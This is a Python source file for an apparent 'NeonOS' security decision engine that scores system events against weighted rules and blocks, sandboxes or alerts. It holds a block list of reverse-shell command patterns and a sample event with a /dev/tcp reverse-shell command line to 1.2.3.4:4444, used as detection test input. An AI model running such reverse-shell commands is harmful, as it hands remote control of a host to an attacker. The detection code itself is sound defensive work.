#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════╗
║   Security Decision Engine v1.0  —  NeonOS           ║
║   Block / Allow / Sandbox — risk-score policy engine ║
╚══════════════════════════════════════════════════════╝
OS's "brain": evaluates any event and decides
what action to take based on real-time risk scoring.
"""
import os, sys, json, time, subprocess, re
from datetime import datetime
from typing import Dict, List, Optional, Tuple
from enum import Enum

C="\033[96m"; G="\033[92m"; R="\033[91m"; Y="\033[93m"
M="\033[95m"; B="\033[1m"; DIM="\033[2m"; RST="\033[0m"
VERSION = "1.0.0"

ENGINE_LOG = os.path.expanduser("~/.neon_decision_engine/decisions.log")
os.makedirs(os.path.dirname(ENGINE_LOG), exist_ok=True)

class Decision(Enum):
    ALLOW   = "ALLOW"
    BLOCK   = "BLOCK"
    SANDBOX = "SANDBOX"
    ALERT   = "ALERT"
    MONITOR = "MONITOR"


# ── Policy Rules ───────────────────────────────────────────────────
# Each rule: (description, condition_fn, decision, weight)
# condition_fn receives the event dict

RULES: List[Tuple[str, callable, Decision, int]] = [

    # CRITICAL — always block
    ("Ransomware extension detected",
     lambda e: any(ext in e.get("file","") for ext in [
         ".locked",".encrypted",".crypt",".cerber",".wnry"]),
     Decision.BLOCK, 95),

    ("Reverse shell pattern",
     lambda e: any(p in e.get("cmdline","") for p in [
         "nc -e","bash -i >&","python -c 'import socket","socat exec"]),
     Decision.BLOCK, 90),

    ("Credential file write attempt",
     lambda e: e.get("action") == "write" and "/etc/shadow" in e.get("file",""),
     Decision.BLOCK, 90),

    ("Malware signature in file",
     lambda e: e.get("malware_sig") is True,
     Decision.BLOCK, 85),

    # HIGH — sandbox or block
    ("Execute from /tmp or /dev/shm",
     lambda e: e.get("action") == "exec" and
               any(p in e.get("file","") for p in ["/tmp/","/dev/shm/"]),
     Decision.SANDBOX, 70),

    ("SSH key modification",
     lambda e: e.get("action") == "write" and ".ssh" in e.get("file",""),
     Decision.BLOCK, 75),

    ("Unknown process with external socket",
     lambda e: e.get("is_unknown_process") and e.get("has_external_socket"),
     Decision.SANDBOX, 65),

    ("USB HID attack pattern",
     lambda e: e.get("event_type") == "usb_hid" and e.get("risk","LOW") in ("HIGH","CRITICAL"),
     Decision.BLOCK, 80),

    ("High-frequency external connections",
     lambda e: e.get("external_conn_count",0) > 10,
     Decision.ALERT, 50),

    # MEDIUM — alert or monitor
    ("New file in sensitive directory",
     lambda e: e.get("event_type") == "new_file" and
               any(p in e.get("file","") for p in ["/etc/","/root/","/.ssh/"]),
     Decision.ALERT, 40),

    ("Process running as root unexpectedly",
     lambda e: e.get("uid") == 0 and e.get("name","") not in
               {"systemd","sshd","cron","init","kernel","journald"},
     Decision.MONITOR, 35),

    ("Suspicious TLD web request",
     lambda e: e.get("event_type") == "web_request" and
               any(e.get("domain","").endswith(tld) for tld in
                   [".tk",".ml",".ga",".cf",".gq"]),
     Decision.ALERT, 30),

    # LOW — allow with monitoring
    ("Normal web traffic",
     lambda e: e.get("event_type") == "web_request" and
               e.get("port") in (80, 443),
     Decision.ALLOW, 5),

    ("Known system process",
     lambda e: e.get("name","") in {
         "systemd","bash","ssh","nginx","python3","journald","cron"},
     Decision.ALLOW, 0),
]


class DecisionEngine:
    def __init__(self):
        self.decisions_made = 0
        self.blocked = 0
        self.sandboxed = 0
        self.alerted = 0

    def evaluate(self, event: Dict) -> Tuple[Decision, int, List[str]]:
        """Evaluate an event and return (decision, risk_score, matched_rules)."""
        matched = []
        total_risk = 0

        for desc, condition, decision, weight in RULES:
            try:
                if condition(event):
                    matched.append((desc, decision, weight))
                    total_risk += weight
            except Exception:
                pass

        total_risk = min(total_risk, 100)

        # Determine final decision (highest-priority rule wins)
        priority = {Decision.BLOCK: 4, Decision.SANDBOX: 3,
                    Decision.ALERT: 2, Decision.MONITOR: 1, Decision.ALLOW: 0}

        if not matched:
            final = Decision.ALLOW if total_risk < 20 else Decision.MONITOR
        else:
            final = max(matched, key=lambda x: priority[x[1]])[1]

        self.decisions_made += 1
        if final == Decision.BLOCK:    self.blocked   += 1
        if final == Decision.SANDBOX:  self.sandboxed += 1
        if final == Decision.ALERT:    self.alerted   += 1

        self._log(event, final, total_risk, [m[0] for m in matched])
        return final, total_risk, [m[0] for m in matched]

    def _log(self, event: Dict, decision: Decision, score: int, rules: List[str]):
        entry = {
            "ts": datetime.now().isoformat(),
            "decision": decision.value,
            "score": score,
            "event": event,
            "matched_rules": rules,
        }
        with open(ENGINE_LOG, "a") as f:
            f.write(json.dumps(entry) + "\n")


def decision_color(d: Decision) -> str:
    return {
        Decision.BLOCK:   R + B,
        Decision.SANDBOX: Y + B,
        Decision.ALERT:   Y,
        Decision.MONITOR: C,
        Decision.ALLOW:   G,
    }.get(d, DIM)


def interactive_eval(engine: DecisionEngine):
    """Interactive event evaluation — type events as JSON."""
    print(f"\n{M}{B}Security Decision Engine v{VERSION} — NeonOS{RST}")
    print(f"{DIM}Enter event JSON or use shortcuts. Type 'quit' to exit.{RST}")
    print(f"\n{C}Example events:{RST}")
    examples = [
        '{"action":"write","file":"/etc/shadow"}',
        '{"cmdline":"bash -i >&/dev/tcp/1.2.3.4/4444","event_type":"exec"}',
        '{"event_type":"usb_hid","risk":"HIGH"}',
        '{"event_type":"web_request","domain":"example.tk","port":80}',
        '{"name":"python3","uid":0}',
    ]
    for ex in examples:
        print(f"  {DIM}{ex}{RST}")

    print()
    while True:
        try:
            raw = input(f"  {C}event> {RST}").strip()
        except (KeyboardInterrupt, EOFError):
            break

        if raw.lower() in ("quit","q","exit"):
            break

        if not raw:
            continue

        try:
            event = json.loads(raw)
        except json.JSONDecodeError as e:
            print(f"  {R}JSON parse error: {e}{RST}")
            continue

        decision, score, rules = engine.evaluate(event)
        dc = decision_color(decision)
        print(f"\n  {dc}► {decision.value}{RST}  risk={score}/100")
        if rules:
            for r in rules:
                print(f"    {DIM}✓ {r}{RST}")
        else:
            print(f"    {DIM}(no specific rules matched — default decision){RST}")
        print()


def batch_eval(engine: DecisionEngine, events: List[Dict]):
    """Evaluate a batch of events and print summary."""
    print(f"\n{M}{B}Security Decision Engine — Batch Evaluation{RST}")
    print(f"  {len(events)} events to evaluate\n")

    results = []
    for ev in events:
        decision, score, rules = engine.evaluate(ev)
        results.append((ev, decision, score, rules))
        dc = decision_color(decision)
        label = ev.get("name") or ev.get("file") or ev.get("event_type") or str(ev)[:40]
        print(f"  {dc}[{decision.value:<8}]{RST}  score={score:<3}  {DIM}{label}{RST}")

    print(f"\n{C}Summary:{RST}")
    print(f"  Total:    {engine.decisions_made}")
    print(f"  {R}Blocked:  {engine.blocked}{RST}")
    print(f"  {Y}Sandboxed:{engine.sandboxed}{RST}")
    print(f"  {Y}Alerted:  {engine.alerted}{RST}")


def live_scan(engine: DecisionEngine, interval: float = 5.0):
    """Continuously evaluate running processes as events."""
    print(f"\n{M}{B}Security Decision Engine — Live Mode{RST}")
    print(f"{DIM}Evaluating all processes every {interval}s  (Ctrl+C to stop){RST}\n")

    try:
        while True:
            raw_procs = subprocess.check_output(
                "ps aux --no-headers", shell=True, stderr=subprocess.DEVNULL
            ).decode().strip().split("\n")

            for line in raw_procs:
                parts = line.split(None, 10)
                if len(parts) < 11:
                    continue
                try:
                    uid_name  = parts[0]
                    pid       = int(parts[1])
                    cmdline   = parts[10]
                    uid       = 0 if uid_name == "root" else 1000
                    proc_name = cmdline.split()[0].split("/")[-1] if cmdline else ""
                except (ValueError, IndexError):
                    continue

                event = {
                    "event_type": "process",
                    "pid": pid, "uid": uid,
                    "name": proc_name, "cmdline": cmdline,
                }

                decision, score, rules = engine.evaluate(event)
                if decision in (Decision.BLOCK, Decision.SANDBOX) and score >= 50:
                    dc = decision_color(decision)
                    ts = datetime.now().strftime("%H:%M:%S")
                    print(f"  [{ts}] {dc}[{decision.value}]{RST} PID={pid} {proc_name}  score={score}")
                    for r in rules:
                        print(f"    {Y}• {r}{RST}")

            time.sleep(interval)

    except KeyboardInterrupt:
        print(f"\n{G}Live scan stopped. {engine.decisions_made} decisions made.{RST}")


def main():
    import argparse
    parser = argparse.ArgumentParser(description="Security Decision Engine — NeonOS")
    parser.add_argument("--interactive", action="store_true", help="Interactive event evaluation")
    parser.add_argument("--live",        action="store_true", help="Live process scan mode")
    parser.add_argument("--interval",    type=float, default=5.0)
    parser.add_argument("--eval",        metavar="JSON", help="Evaluate a single event JSON string")
    args = parser.parse_args()

    engine = DecisionEngine()

    if args.eval:
        try:
            event = json.loads(args.eval)
        except json.JSONDecodeError as e:
            print(f"{R}JSON error: {e}{RST}")
            return
        decision, score, rules = engine.evaluate(event)
        dc = decision_color(decision)
        print(f"\n{dc}Decision: {decision.value}{RST}  risk={score}/100")
        for r in rules:
            print(f"  {DIM}✓ {r}{RST}")

    elif args.live:
        live_scan(engine, args.interval)

    else:
        interactive_eval(engine)


if __name__ == "__main__":
    main()
